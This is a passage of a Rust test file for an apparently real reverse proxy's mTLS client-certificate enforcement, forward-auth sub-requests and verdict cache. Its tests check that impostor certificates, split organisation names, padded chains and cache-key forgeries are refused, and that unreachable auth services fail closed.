    params.is_ca = rcgen::IsCa::Ca(rcgen::BasicConstraints::Unconstrained);
    params
        .distinguished_name
        .push(rcgen::DnType::CommonName, cn);
    let key = rcgen::KeyPair::generate_for(&rcgen::PKCS_ECDSA_P256_SHA256).unwrap();
    let pem = params.self_signed(&key).unwrap().pem();
    MtlsTestCa {
        pem,
        issuer: rcgen::Issuer::new(params, key),
    }
}

/// The digest the listener records for a client presenting a leaf of
/// `ca` with subject `O=org`, through the same parser the rustls stream
/// uses for `organization`.
fn client_digest(ca: &MtlsTestCa, org: &str) -> lorica_core::protocols::tls::SslDigest {
    client_digest_full(ca, &[org], &[])
}

/// [`client_digest`] with `tail` sent after the end-entity, as a client
/// sends intermediates.
fn client_digest_with_chain_tail(
    ca: &MtlsTestCa,
    org: &str,
    tail: &[Vec<u8>],
) -> lorica_core::protocols::tls::SslDigest {
    client_digest_full(ca, &[org], tail)
}

/// The digest for a leaf of `ca` whose subject carries one `O=` per
/// entry of `organizations` (at most two: rcgen keys a name by attribute
/// type, so the second goes in under the organizationName OID spelled as
/// a custom type), filled as `SslDigest::from_stream` fills it.
fn client_digest_full(
    ca: &MtlsTestCa,
    organizations: &[&str],
    tail: &[Vec<u8>],
) -> lorica_core::protocols::tls::SslDigest {
    const ORGANIZATION_NAME_OID: [u64; 4] = [2, 5, 4, 10];
    assert!(
        organizations.len() <= 2,
        "test setup: at most two O= values"
    );
    let mut params = rcgen::CertificateParams::new(Vec::new()).unwrap();
    params
        .distinguished_name
        .push(rcgen::DnType::CommonName, "client");
    if let Some(first) = organizations.first() {
        params
            .distinguished_name
            .push(rcgen::DnType::OrganizationName, *first);
    }
    if let Some(second) = organizations.get(1) {
        params.distinguished_name.push(
            rcgen::DnType::CustomDnType(ORGANIZATION_NAME_OID.to_vec()),
            *second,
        );
    }
    let key = rcgen::KeyPair::generate_for(&rcgen::PKCS_ECDSA_P256_SHA256).unwrap();
    let der = params.signed_by(&key, &ca.issuer).unwrap().der().to_vec();
    let (peer_organizations, serial) =
        lorica_core::utils::tls::get_organizations_serial_bytes(&der).unwrap();
    let mut digest = lorica_core::protocols::tls::SslDigest::new(
        "TLS13_AES_128_GCM_SHA256",
        "TLSv1.3",
        (!peer_organizations.is_empty()).then(|| peer_organizations.concat()),
        Some(serial),
        vec![1],
    );
    digest.peer_organizations = peer_organizations;
    digest.peer_cert_chain = lorica_core::protocols::tls::PeerCertChain::new(
        std::iter::once(der.as_slice()).chain(tail.iter().map(Vec::as_slice)),
    );
    digest
}

#[test]
fn test_route_client_cert_two_o_values_never_join_into_an_allowed_org() {
    let ca_b = mtls_test_ca("CA B");
    let split = client_digest_full(&ca_b, &["Ac", "me"], &[]);
    // Upstream's joined field reads `Acme`; the policy must not.
    assert_eq!(split.organization.as_deref(), Some("Acme"));
    assert_eq!(split.peer_organizations, orgs(&["Ac", "me"]));
    assert_eq!(
        judge(&split, &route_enforcer(&ca_b, true, vec!["Acme"])),
        Some(495)
    );
    assert_eq!(
        judge(&split, &route_enforcer(&ca_b, true, vec!["me"])),
        None
    );
}

fn route_enforcer(ca: &MtlsTestCa, required: bool, orgs: Vec<&str>) -> MtlsEnforcer {
    init_mtls_crypto();
    MtlsEnforcer::from_config(
        "route-b",
        &MtlsConfig {
            ca_cert_pem: ca.pem.clone(),
            required,
            allowed_organizations: orgs.into_iter().map(String::from).collect(),
        },
    )
}

fn judge(digest: &lorica_core::protocols::tls::SslDigest, enforcer: &MtlsEnforcer) -> Option<u16> {
    evaluate_mtls(enforcer, route_client_cert(Some(digest), enforcer))
}

#[test]
fn test_route_client_cert_other_ca_leaf_refused_on_required_route() {
    let ca_a = mtls_test_ca("CA A");
    let ca_b = mtls_test_ca("CA B");
    let digest = client_digest(&ca_a, "Acme");
    let route_b = route_enforcer(&ca_b, true, vec![]);
    assert_eq!(
        route_client_cert(Some(&digest), &route_b),
        RouteClientCert::Untrusted
    );
    assert_eq!(judge(&digest, &route_b), Some(495));
}

#[test]
fn test_route_client_cert_other_ca_leaf_carries_no_identity_on_optional_route() {
    let ca_a = mtls_test_ca("CA A");
    let ca_b = mtls_test_ca("CA B");
    let digest = client_digest(&ca_a, "Acme");
    // An allowlist that would refuse "Acme" is not consulted: the
    // certificate is no identity here, and the route admits anonymous
    // clients.
    let route_b = route_enforcer(&ca_b, false, vec!["Beta"]);
    assert_eq!(
        route_client_cert(Some(&digest), &route_b),
        RouteClientCert::Untrusted
    );
    assert_eq!(judge(&digest, &route_b), None);
}

#[test]
fn test_route_client_cert_own_ca_leaf_accepted() {
    let ca_b = mtls_test_ca("CA B");
    let digest = client_digest(&ca_b, "Beta");
    let route_b = route_enforcer(&ca_b, true, vec![]);
    assert_eq!(
        route_client_cert(Some(&digest), &route_b),
        RouteClientCert::Verified {
            organizations: &orgs(&["Beta"])
        }
    );
    assert_eq!(judge(&digest, &route_b), None);
}

#[test]
fn test_route_client_cert_allowlist_applies_after_chain_verification() {
    let ca_b = mtls_test_ca("CA B");
    let route_b = route_enforcer(&ca_b, true, vec!["Beta"]);
    assert_eq!(judge(&client_digest(&ca_b, "Beta"), &route_b), None);
    assert_eq!(judge(&client_digest(&ca_b, "Gamma"), &route_b), Some(495));
    let optional_b = route_enforcer(&ca_b, false, vec!["Beta"]);
    assert_eq!(
        judge(&client_digest(&ca_b, "Gamma"), &optional_b),
        Some(495)
    );
}

#[test]
fn test_route_client_cert_other_ca_leaf_with_the_allowed_org_refused() {
    // CA A can write any O= it likes: B's allowlist is no defence
    // without B's chain check.
    let ca_a = mtls_test_ca("CA A");
    let ca_b = mtls_test_ca("CA B");
    let impostor = client_digest(&ca_a, "Beta");
    assert_eq!(
        judge(&impostor, &route_enforcer(&ca_b, true, vec!["Beta"])),
        Some(495)
    );
    assert_eq!(
        route_client_cert(Some(&impostor), &route_enforcer(&ca_b, false, vec!["Beta"])),
        RouteClientCert::Untrusted
    );
}

#[test]
fn test_route_client_cert_absent_without_digest_or_chain() {
    let ca_b = mtls_test_ca("CA B");
    let route_b = route_enforcer(&ca_b, true, vec![]);
    assert_eq!(route_client_cert(None, &route_b), RouteClientCert::Absent);
    let no_cert = lorica_core::protocols::tls::SslDigest::new(
        "TLS13_AES_128_GCM_SHA256",
        "TLSv1.3",
        None,
        None,
        Vec::new(),
    );
    assert_eq!(
        route_client_cert(Some(&no_cert), &route_b),
        RouteClientCert::Absent
    );
    assert_eq!(judge(&no_cert, &route_b), Some(496));
}

#[test]
fn test_route_client_cert_unusable_bundle_verifies_nothing() {
    let ca_b = mtls_test_ca("CA B");
    let digest = client_digest(&ca_b, "Beta");
    let mut route = route_enforcer(&ca_b, true, vec![]);
    route.client_verifier = None;
    assert_eq!(
        route_client_cert(Some(&digest), &route),
        RouteClientCert::Untrusted
    );
    assert_eq!(judge(&digest, &route), Some(495));
}

#[test]
fn test_route_client_cert_chain_over_the_bound_is_refused_although_its_leaf_verifies() {
    // Unused extra intermediates do not fail webpki, so without the
    // bound this chain verifies on its own CA's route. Over the bound
    // it is presented and never verified: 495 on a required route,
    // anonymous on an optional one, never an identity.
    use lorica_core::protocols::tls::PeerCertChain;
    let ca_b = mtls_test_ca("CA B");
    let padding = vec![vec![0x30; 512]; PeerCertChain::MAX_CERTIFICATES];
    let padded = client_digest_with_chain_tail(&ca_b, "Beta", &padding);
    assert!(padded.peer_cert_chain.is_truncated());
    let route_b = route_enforcer(&ca_b, true, vec![]);
    assert_eq!(
        route_client_cert(Some(&padded), &route_b),
        RouteClientCert::Untrusted
    );
    assert_eq!(judge(&padded, &route_b), Some(495));
    assert_eq!(
        judge(&padded, &route_enforcer(&ca_b, false, vec!["Beta"])),
        None
    );

    // The same leaf with a tail inside the bound verifies.
    let within = client_digest_with_chain_tail(&ca_b, "Beta", &padding[..2]);
    assert!(matches!(
        route_client_cert(Some(&within), &route_b),
        RouteClientCert::Verified { .. }
    ));
}

#[test]
fn test_route_client_cert_verdict_is_kept_per_connection_and_route() {
    let ca_a = mtls_test_ca("CA A");
    let ca_b = mtls_test_ca("CA B");
    let digest = client_digest(&ca_a, "Acme");
    let route_a = route_enforcer(&ca_a, true, vec![]);
    let route_b = route_enforcer(&ca_b, true, vec![]);
    let key_a = route_a.client_verifier.as_ref().unwrap().memo_key();
    let key_b = route_b.client_verifier.as_ref().unwrap().memo_key();

    assert_eq!(judge(&digest, &route_a), None);
    assert_eq!(judge(&digest, &route_b), Some(495));
    assert_eq!(digest.peer_chain_verdicts.get(key_a), Some(true));
    assert_eq!(digest.peer_chain_verdicts.get(key_b), Some(false));

    // The recorded verdict is what later requests on the connection
    // read: overwrite it and the chain is not verified again.
    digest.peer_chain_verdicts.record(key_a, false);
    assert_eq!(judge(&digest, &route_a), Some(495));
}

#[test]
fn test_route_client_cert_reload_renews_the_verdict() {
    // A reload rebuilds the enforcer, hence a new memo key: a CA change
    // reaches connections already open.
    let ca_a = mtls_test_ca("CA A");
    let ca_b = mtls_test_ca("CA B");
    let digest = client_digest(&ca_a, "Acme");
    assert_eq!(
        judge(&digest, &route_enforcer(&ca_b, true, vec![])),
        Some(495)
    );
    assert_eq!(judge(&digest, &route_enforcer(&ca_a, true, vec![])), None);
}

// ---- mtls_refusal_status: 421 on a connection opened for another host ----

#[test]
fn test_mtls_refusal_is_421_when_the_connection_names_another_host() {
    let required = enforcer(true, vec![]);
    for client_cert in [RouteClientCert::Absent, RouteClientCert::Untrusted] {
        assert_eq!(
            mtls_refusal_status(
                &required,
                client_cert,
                HandshakeName::ServerName("a.example.com"),
                "b.example.com"
            ),
            Some(421),
            "{client_cert:?}"
        );
        // Server names compare in canonical form.
        assert_eq!(
            mtls_refusal_status(
                &required,
                client_cert,
                HandshakeName::ServerName("A.Example.com."),
                "b.example.com"
            ),
            Some(421),
            "{client_cert:?}"
        );
    }
}

/// A connection without a server name was opened for an address and got
/// the certificate of the local address; a request on it naming a DNS
/// host was coalesced there, and a new connection would name the host.
#[test]
fn test_mtls_refusal_is_421_for_a_dns_host_on_a_connection_without_server_name() {
    let required = enforcer(true, vec![]);
    for client_cert in [RouteClientCert::Absent, RouteClientCert::Untrusted] {
        assert_eq!(
            mtls_refusal_status(
                &required,
                client_cert,
                HandshakeName::NoServerName,
                "app.example.com"
            ),
            Some(421),
            "{client_cert:?}"
        );
    }
}

#[test]
fn test_mtls_refusal_keeps_495_and_496_on_the_host_the_connection_names() {
    let required = enforcer(true, vec![]);
    let cases = [
        (HandshakeName::ServerName("b.example.com"), "b.example.com"),
        (HandshakeName::ServerName("B.EXAMPLE.COM"), "b.example.com"),
        // No server name, and the request names an address: the
        // connection was opened for it, and a new one would be too.
        (HandshakeName::NoServerName, "192.0.2.10"),
        (HandshakeName::NoServerName, "[2001:db8::1]"),
        // Plaintext: no connection ever carries a certificate.
        (HandshakeName::Plaintext, "b.example.com"),
        (HandshakeName::Plaintext, "192.0.2.10"),
    ];
    for (handshake, host) in cases {
        assert_eq!(
            mtls_refusal_status(&required, RouteClientCert::Absent, handshake, host),
            Some(496),
            "{handshake:?} {host}"
        );
        assert_eq!(
            mtls_refusal_status(&required, RouteClientCert::Untrusted, handshake, host),
            Some(495),
            "{handshake:?} {host}"
        );
    }
}

#[test]
fn test_mtls_refusal_keeps_495_for_an_allowlist_miss_and_passes_what_passes() {
    // A certificate this route's CA issued was meant for this route: a
    // new connection would not change the allowlist's verdict.
    let gamma = orgs(&["Gamma"]);
    assert_eq!(
        mtls_refusal_status(
            &enforcer(true, vec!["Acme"]),
            verified(&gamma),
            HandshakeName::ServerName("a.example.com"),
            "b.example.com"
        ),
        Some(495)
    );
    assert_eq!(
        mtls_refusal_status(
            &enforcer(true, vec!["Acme"]),
            verified(&gamma),
            HandshakeName::NoServerName,
            "b.example.com"
        ),
        Some(495)
    );
    // Nothing that passes becomes a refusal.
    assert_eq!(
        mtls_refusal_status(
            &enforcer(false, vec![]),
            RouteClientCert::Untrusted,
            HandshakeName::ServerName("a.example.com"),
            "b.example.com"
        ),
        None
    );
}

#[test]
fn test_build_mirror_url_strips_trailing_slash_on_base() {
    assert_eq!(
        build_mirror_url("http://h/", "/p"),
        Some("http://h/p".to_string())
    );
}

#[test]
fn test_build_mirror_url_adds_leading_slash_to_path() {
    assert_eq!(
        build_mirror_url("http://h", "p"),
        Some("http://h/p".to_string())
    );
}

#[test]
fn test_build_mirror_url_rejects_invalid() {
    assert!(build_mirror_url("", "/").is_none());
    // Space in host is invalid per URI grammar.
    assert!(build_mirror_url("has spaces", "/").is_none());
}

// ---- Forward auth ----

fn fauth_req(method: &str, path: &str, headers: &[(&str, &str)]) -> lorica_http::RequestHeader {
    let mut req = lorica_http::RequestHeader::build(method, path.as_bytes(), None).unwrap();
    for (k, v) in headers {
        req.insert_header((*k).to_string(), *v).unwrap();
    }
    req
}

fn header_by(pairs: &[(String, String)], name: &str) -> Option<String> {
    pairs
        .iter()
        .find(|(n, _)| n.eq_ignore_ascii_case(name))
        .map(|(_, v)| v.clone())
}

#[test]
fn test_build_forward_auth_headers_includes_xff_and_context() {
    let req = fauth_req(
        "POST",
        "/admin/delete?id=7",
        &[
            ("host", "app.example.com"),
            ("cookie", "session=abc"),
            ("authorization", "Bearer tok"),
            ("user-agent", "curl/8"),
        ],
    );
    let out = build_forward_auth_headers(&req, Some("203.0.113.9"), "https");

    assert_eq!(
        header_by(&out, "X-Forwarded-Method").as_deref(),
        Some("POST")
    );
    assert_eq!(
        header_by(&out, "X-Forwarded-Proto").as_deref(),
        Some("https")
    );
    assert_eq!(
        header_by(&out, "X-Forwarded-Host").as_deref(),
        Some("app.example.com")
    );
    assert_eq!(
        header_by(&out, "X-Forwarded-Uri").as_deref(),
        Some("/admin/delete?id=7")
    );
    assert_eq!(
        header_by(&out, "X-Forwarded-For").as_deref(),
        Some("203.0.113.9")
    );
    assert_eq!(header_by(&out, "Cookie").as_deref(), Some("session=abc"));
    assert_eq!(
        header_by(&out, "Authorization").as_deref(),
        Some("Bearer tok")
    );
    assert_eq!(header_by(&out, "User-Agent").as_deref(), Some("curl/8"));
}

#[test]
fn test_build_forward_auth_headers_omits_missing_optionals() {
    // No cookie, no authorization, no client IP -> those headers
    // must NOT appear at all. Sending an empty Cookie would
    // intrude on auth services that look up sessions from that
    // header - they would 401 instead of treating as "no session".
    let req = fauth_req("GET", "/", &[("host", "h")]);
    let out = build_forward_auth_headers(&req, None, "http");
    assert!(header_by(&out, "Cookie").is_none());
    assert!(header_by(&out, "Authorization").is_none());
    assert!(header_by(&out, "X-Forwarded-For").is_none());
    // Required headers still present.
    assert_eq!(
        header_by(&out, "X-Forwarded-Method").as_deref(),
        Some("GET")
    );
    assert_eq!(
        header_by(&out, "X-Forwarded-Proto").as_deref(),
        Some("http")
    );
    assert_eq!(header_by(&out, "X-Forwarded-Uri").as_deref(), Some("/"));
}

#[test]
fn test_build_forward_auth_headers_uses_slash_for_empty_uri() {
    // `http::Uri` normalises an empty path to "". Check we still
    // send "/" so the auth service sees something parseable.
    let req = fauth_req("GET", "/", &[]);
    let out = build_forward_auth_headers(&req, None, "http");
    assert_eq!(header_by(&out, "X-Forwarded-Uri").as_deref(), Some("/"));
}

#[tokio::test]
async fn test_run_forward_auth_timeout_is_fail_closed() {
    // Point at a never-responding TCP listener to drive the timeout
    // branch. `run_forward_auth` must return FailClosed (not Deny),
    // so the caller fails the request with 503 rather than the
    // typical 401.
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    // Accept but never reply.
    tokio::spawn(async move {
        loop {
            let _ = listener.accept().await;
            // swallow; connection stays open idle
        }
    });
    let cfg = lorica_config::models::ForwardAuthConfig {
        address: format!("http://{addr}/verify"),
        timeout_ms: 150,
        response_headers: vec![],
        verdict_cache_ttl_ms: 0,
    };
    let req = fauth_req("GET", "/", &[("host", "x")]);
    let outcome = run_forward_auth(&cfg, &req, None, "http").await;
    match outcome {
        ForwardAuthOutcome::FailClosed { reason } => {
            assert!(
                reason.to_lowercase().contains("timeout")
                    || reason.to_lowercase().contains("unreachable")
                    || reason.to_lowercase().contains("operation timed out"),
                "reason should mention a timeout/unreachable, got: {reason}"
            );
        }
        other => panic!("expected FailClosed on timeout, got {other:?}"),
    }
}

#[tokio::test]
async fn a_request_target_outside_ascii_reaches_the_auth_service_as_its_bytes() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let (head_tx, head_rx) = tokio::sync::oneshot::channel::<Vec<u8>>();
    tokio::spawn(async move {
        let (mut stream, _) = listener.accept().await.unwrap();
        let mut head = Vec::new();
        let mut chunk = [0u8; 4096];
        while !head.windows(4).any(|w| w == b"\r\n\r\n") {
            match stream.read(&mut chunk).await {
                Ok(0) | Err(_) => break,
                Ok(n) => head.extend_from_slice(&chunk[..n]),
            }
        }
        let _ = stream
            .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
            .await;
        let _ = head_tx.send(head);
    });
    let cfg = lorica_config::models::ForwardAuthConfig {
        address: format!("http://{addr}/verify"),
        timeout_ms: 2_000,
        response_headers: vec![],
        verdict_cache_ttl_ms: 0,
    };
    let req = fauth_req("GET", "/café?q=é", &[("host", "app.example.com")]);

    let outcome = run_forward_auth(&cfg, &req, None, "http").await;

    assert!(
        matches!(outcome, ForwardAuthOutcome::Allow { .. }),
        "expected Allow, got {outcome:?}"
    );
    let head = head_rx.await.expect("the auth service saw the request");
    let expected: &[u8] = "\r\nx-forwarded-uri: /café?q=é\r\n".as_bytes();
    assert!(
        head.to_ascii_lowercase()
            .windows(expected.len())
            .any(|w| w == expected.to_ascii_lowercase()),
        "head was {:?}",
        String::from_utf8_lossy(&head)
    );
}

/// An auth service that answers every sub-request with `reply`, and
/// the number of sub-requests it has seen.
async fn spawn_canned_auth_service(
    reply: &'static [u8],
) -> (std::net::SocketAddr, Arc<std::sync::atomic::AtomicU32>) {
    use std::sync::atomic::Ordering;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let calls = Arc::new(std::sync::atomic::AtomicU32::new(0));
    let calls_seen = calls.clone();
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (mut stream, _) = match listener.accept().await {
                Ok(pair) => pair,
                Err(_) => return,
            };
            calls_seen.fetch_add(1, Ordering::SeqCst);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let _ = stream.read(&mut buf).await;
                let _ = stream.write_all(reply).await;
                let _ = stream.shutdown().await;
            });
        }
    });
    (addr, calls)
}

#[tokio::test]
async fn an_auth_reply_header_outside_ascii_is_kept_as_its_bytes() {
    // One value in UTF-8, one holding a lone obs-text byte: both are
    // valid header values, and `to_str` refuses both.
    let (addr, _) = spawn_canned_auth_service(
        b"HTTP/1.1 200 OK\r\n\
          Remote-Name: \xc3\x9cn\xc3\xafcode User\r\n\
          Remote-Groups: caf\xe9\r\n\
          Content-Length: 0\r\nConnection: close\r\n\r\n",
    )
    .await;
    let cfg = lorica_config::models::ForwardAuthConfig {
        address: format!("http://{addr}/verify"),
        timeout_ms: 2_000,
        response_headers: vec!["Remote-Name".into(), "Remote-Groups".into()],
        verdict_cache_ttl_ms: 0,
    };
    let req = fauth_req("GET", "/", &[("host", "app.example.com")]);

    let outcome = run_forward_auth(&cfg, &req, None, "http").await;

    match outcome {
        ForwardAuthOutcome::Allow { response_headers } => assert_eq!(
            *response_headers,
            [
                (
                    "Remote-Name".to_string(),
                    "Ünïcode User".as_bytes().to_vec()
                ),
                ("Remote-Groups".to_string(), b"caf\xe9".to_vec()),
            ]
        ),
        other => panic!("expected Allow, got {other:?}"),
    }
}

#[tokio::test]
async fn a_denying_reply_header_outside_ascii_reaches_the_client_as_its_bytes() {
    let (addr, _) = spawn_canned_auth_service(
        b"HTTP/1.1 302 Found\r\n\
          Location: https://auth.example.com/login?rd=/caf\xc3\xa9\r\n\
          Content-Length: 0\r\nConnection: close\r\n\r\n",
    )
    .await;
    let cfg = lorica_config::models::ForwardAuthConfig {
        address: format!("http://{addr}/verify"),
        timeout_ms: 2_000,
        response_headers: vec![],
        verdict_cache_ttl_ms: 0,
    };
    let req = fauth_req("GET", "/", &[("host", "app.example.com")]);

    let outcome = run_forward_auth(&cfg, &req, None, "http").await;

    match outcome {
        ForwardAuthOutcome::Deny {
            status, headers, ..
        } => {
            assert_eq!(status, 302);
            let location = headers
                .iter()
                .find(|(name, _)| name.eq_ignore_ascii_case("location"))
                .map(|(_, value)| value.as_slice());
            assert_eq!(
                location,
                Some("https://auth.example.com/login?rd=/café".as_bytes())
            );
        }
        other => panic!("expected Deny, got {other:?}"),
    }
}

#[tokio::test]
async fn a_no_store_directive_beside_a_byte_outside_ascii_still_bars_the_cache() {
    use std::sync::atomic::Ordering;

    let (addr, calls) = spawn_canned_auth_service(
        b"HTTP/1.1 200 OK\r\n\
          Cache-Control: no-store, x-note=\"caf\xc3\xa9\"\r\n\
          Content-Length: 0\r\nConnection: close\r\n\r\n",
    )
    .await;
    let cfg = lorica_config::models::ForwardAuthConfig {
        address: format!("http://{addr}/verify"),
        timeout_ms: 2_000,
        response_headers: vec![],
        verdict_cache_ttl_ms: 30_000,
    };
    let req = fauth_req("GET", "/", &[("host", "x"), ("cookie", "session=abc")]);

    for _ in 0..2 {
        let outcome = run_forward_auth_keyed(
            &cfg,
            &req,
            None,
            "http",
            "no-store-outside-ascii-route",
            &VerdictCacheEngine::Local,
        )
        .await;
        assert!(matches!(outcome, ForwardAuthOutcome::Allow { .. }));
    }
    assert_eq!(
        calls.load(Ordering::SeqCst),
        2,
        "a verdict the auth service marked no-store must not be served from the cache"
    );
}

#[tokio::test]
async fn test_run_forward_auth_unreachable_is_fail_closed() {
    // Bind a port, immediately drop the listener -> next connect
    // gets refused. Must fail closed, NOT bypass auth.
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    drop(listener);
    let cfg = lorica_config::models::ForwardAuthConfig {
        address: format!("http://{addr}/verify"),
        timeout_ms: 500,
        response_headers: vec![],
        verdict_cache_ttl_ms: 0,
    };
    let req = fauth_req("GET", "/", &[("host", "x")]);
    let outcome = run_forward_auth(&cfg, &req, None, "http").await;
    assert!(matches!(outcome, ForwardAuthOutcome::FailClosed { .. }));
}

// ---- Forward auth verdict cache ----

/// The verdict identity of `req`, from the headers its sub-request
/// would carry.
fn identity_of(req: &lorica_http::RequestHeader) -> Option<String> {
    verdict_identity(&build_forward_auth_headers(
        req,
        Some("192.0.2.10"),
        "https",
    ))
}

#[test]
fn test_verdict_cache_key_without_cookie_is_none() {
    // No cookie = no session identity = we must refuse to cache
    // (otherwise an anonymous request could leak an earlier user's
    // Allow verdict to another anonymous request).
    let req = fauth_req("GET", "/", &[("host", "x"), ("authorization", "Bearer t")]);
    assert!(identity_of(&req).is_none());
}

#[test]
fn test_verdict_cache_key_varies_by_route() {
    // Same request on two different routes must produce different
    // cache keys so a verdict allowed on route A cannot be served
    // on route B (different mTLS / forward-auth policy).
    let req = fauth_req("GET", "/", &[("host", "x"), ("cookie", "session=abc")]);
    let identity = identity_of(&req).unwrap();
    assert_ne!(
        verdict_cache_key("route-a", &identity),
        verdict_cache_key("route-b", &identity)
    );
}

#[test]
fn test_verdict_cache_key_varies_by_cookie() {
    let req_a = fauth_req("GET", "/", &[("host", "x"), ("cookie", "session=aaa")]);
    let req_b = fauth_req("GET", "/", &[("host", "x"), ("cookie", "session=bbb")]);
    assert_ne!(identity_of(&req_a), identity_of(&req_b));
}

#[test]
fn test_verdict_cache_key_stable_for_same_inputs() {
    let req = fauth_req("GET", "/", &[("host", "x"), ("cookie", "session=abc")]);
    assert_eq!(identity_of(&req), identity_of(&req));
}

#[test]
fn a_verdict_identity_changes_with_every_header_the_auth_service_is_sent() {
    // Derived from the sub-request's own list, so a header added to it
    // later is covered without this test naming it.
    let req = fauth_req(
        "POST",
        "/admin?id=7",
        &[
            ("host", "app.example.com"),
            ("cookie", "session=abc"),
            ("authorization", "Bearer tok"),
            ("user-agent", "curl/8"),
        ],
    );
    let sent = build_forward_auth_headers(&req, Some("192.0.2.10"), "https");
    let identity = verdict_identity(&sent).unwrap();
    for (i, (name, _)) in sent.iter().enumerate() {
        let mut changed = sent.clone();
        changed[i].1.push('x');
        assert_ne!(
            verdict_identity(&changed).as_deref(),
            Some(identity.as_str()),
            "a different {name} must not share the verdict"
        );
        if name.eq_ignore_ascii_case("cookie") {
            continue;
        }
        let mut without = sent.clone();
        without.remove(i);
        assert_ne!(
            verdict_identity(&without).as_deref(),
            Some(identity.as_str()),
            "a request without {name} must not share the verdict"
        );
    }
}

#[test]
fn a_verdict_identity_cannot_be_forged_by_moving_a_boundary() {
    let a = vec![
        ("Cookie".to_string(), "ab".to_string()),
        ("X".to_string(), "c".to_string()),
    ];
    let b = vec![
        ("Cookie".to_string(), "a".to_string()),
        ("bX".to_string(), "c".to_string()),
    ];
    assert_ne!(verdict_identity(&a), verdict_identity(&b));
}

#[tokio::test]
async fn test_verdict_cache_hit_served_without_upstream_call() {
    use std::sync::atomic::{AtomicU32, Ordering};
    let calls = Arc::new(AtomicU32::new(0));
    let calls_c = calls.clone();
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (mut stream, _) = match listener.accept().await {
                Ok(p) => p,
                Err(_) => return,
            };
            calls_c.fetch_add(1, Ordering::SeqCst);
            tokio::spawn(async move {
                use tokio::io::{AsyncReadExt, AsyncWriteExt};
                let mut buf = [0u8; 2048];
                let _ = stream.read(&mut buf).await;
                let resp = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok";
                let _ = stream.write_all(resp).await;
                let _ = stream.shutdown().await;
            });
        }
    });

    let cfg = lorica_config::models::ForwardAuthConfig {
        address: format!("http://{addr}/verify"),
        timeout_ms: 2_000,
        response_headers: vec![],
        verdict_cache_ttl_ms: 30_000,
    };
    let req = fauth_req("GET", "/", &[("host", "x"), ("cookie", "session=abc")]);

    verdict_cache_reset_for_test();

    let r1 = run_forward_auth_keyed(
        &cfg,
        &req,
        None,
        "http",
        "cache-hit-route",
        &VerdictCacheEngine::Local,
    )
    .await;
    assert!(matches!(r1, ForwardAuthOutcome::Allow { .. }));
    let r2 = run_forward_auth_keyed(
        &cfg,
        &req,
        None,
        "http",
        "cache-hit-route",
        &VerdictCacheEngine::Local,
    )
    .await;
    assert!(matches!(r2, ForwardAuthOutcome::Allow { .. }));
    assert_eq!(
        calls.load(Ordering::SeqCst),
        1,
        "second request must be served from cache (no auth call)"
    );
}

#[tokio::test]
async fn test_verdict_cache_honors_auth_no_store_directive() {
    use std::sync::atomic::{AtomicU32, Ordering};
    let calls = Arc::new(AtomicU32::new(0));
    let calls_c = calls.clone();
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (mut stream, _) = match listener.accept().await {
                Ok(p) => p,
                Err(_) => return,
            };
            calls_c.fetch_add(1, Ordering::SeqCst);
            tokio::spawn(async move {
                use tokio::io::{AsyncReadExt, AsyncWriteExt};
                let mut buf = [0u8; 2048];
                let _ = stream.read(&mut buf).await;
                let resp = b"HTTP/1.1 200 OK\r\nCache-Control: no-store\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok";
                let _ = stream.write_all(resp).await;
                let _ = stream.shutdown().await;
            });
        }
    });

    let cfg = lorica_config::models::ForwardAuthConfig {
        address: format!("http://{addr}/verify"),
        timeout_ms: 2_000,
        response_headers: vec![],
        verdict_cache_ttl_ms: 30_000,
    };
    let req = fauth_req(
        "GET",
        "/",
        &[("host", "x"), ("cookie", "session=no-store-abc")],
    );

    verdict_cache_reset_for_test();

    let _ = run_forward_auth_keyed(
        &cfg,
        &req,
        None,
        "http",
        "ns-route",
        &VerdictCacheEngine::Local,
    )
    .await;
    let _ = run_forward_auth_keyed(
        &cfg,
        &req,
        None,
        "http",
        "ns-route",
        &VerdictCacheEngine::Local,
    )
    .await;
    assert_eq!(
        calls.load(Ordering::SeqCst),
        2,
        "Cache-Control: no-store must prevent caching"
    );
}

#[test]
fn test_verdict_cache_key_concatenates_with_nul_separator() {
    // Regression: earlier versions used a 64-bit DefaultHasher as
    // the cache key, leaving a small birthday-collision window
    // where user B could receive user A's cached Allow headers.
    // The identity is a full SHA-256, behind the route id and a NUL
    // no route id can fake.
    let req = fauth_req("GET", "/", &[("cookie", "abc")]);
    let identity = identity_of(&req).unwrap();
    assert_eq!(identity.len(), 64);
    assert!(identity.bytes().all(|b| b.is_ascii_hexdigit()));
    assert_eq!(verdict_cache_key("a", &identity), format!("a\0{identity}"));
}

/// Two requests through a route whose allow answers are cached, and
/// how many sub-requests the auth service saw for them.
async fn sub_requests_for(
    first: &lorica_http::RequestHeader,
    second: &lorica_http::RequestHeader,
) -> u32 {
    use std::sync::atomic::Ordering;

    let (addr, calls) = spawn_canned_auth_service(
        b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
    )
    .await;
    let cfg = lorica_config::models::ForwardAuthConfig {
        address: format!("http://{addr}/verify"),
        timeout_ms: 2_000,
        response_headers: vec![],
        verdict_cache_ttl_ms: 30_000,
    };
    // A route id of its own per call, as the cache is process-wide.
    let route_id = format!("identity-route-{addr}");
    for req in [first, second] {
        let outcome = run_forward_auth_keyed(
            &cfg,
            req,
            Some("192.0.2.10"),
            "https",
            &route_id,
            &VerdictCacheEngine::Local,
        )
        .await;
